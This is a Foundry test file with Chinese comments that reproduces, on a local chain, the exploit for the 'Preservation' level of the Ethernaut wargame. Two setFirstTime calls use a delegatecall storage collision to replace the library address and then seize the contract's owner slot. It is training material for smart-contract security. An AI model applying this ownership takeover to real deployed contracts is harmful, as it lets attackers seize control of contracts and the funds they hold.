// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test} from "forge-std/Test.sol";
import {Preservation, LibraryContract} from "../src/Preservation.sol";
import {Attack} from "../src/Attack.sol";

// Ethernaut 第 16 关 Preservation 的 Foundry PoC：
// 第一步 setFirstTime 把帮手地址写进主合约 0 号槽（顶掉库地址），
// 第二步再调 setFirstTime，借到的已是帮手自己的 setTime，
// 它写自己 2 号槽的变量——落在主合约 2 号槽，正是 owner。
// 本地复现用户已在 Sepolia 上通关的打法。
contract PreservationPoC is Test {
    Preservation target;
    Attack attack;
    address level = makeAddr("level");

    function setUp() public {
        LibraryContract lib1 = new LibraryContract();
        LibraryContract lib2 = new LibraryContract();
        // 由"关卡方"部署主合约：owner 初始是它，不是攻击者
        vm.prank(level);
        target = new Preservation(address(lib1), address(lib2));
        attack = new Attack();
    }

    function testDelegatecallOverwritesOwner() public {
        assertEq(target.owner(), level);
        // 第一步：顶掉 0 号槽的库地址
        target.setFirstTime(uint256(uint160(address(attack))));
        assertEq(target.timeZone1Library(), address(attack));
        // 第二步：借帮手的代码写 2 号槽
        target.setFirstTime(0);
        assertEq(target.owner(), address(this));
    }
}
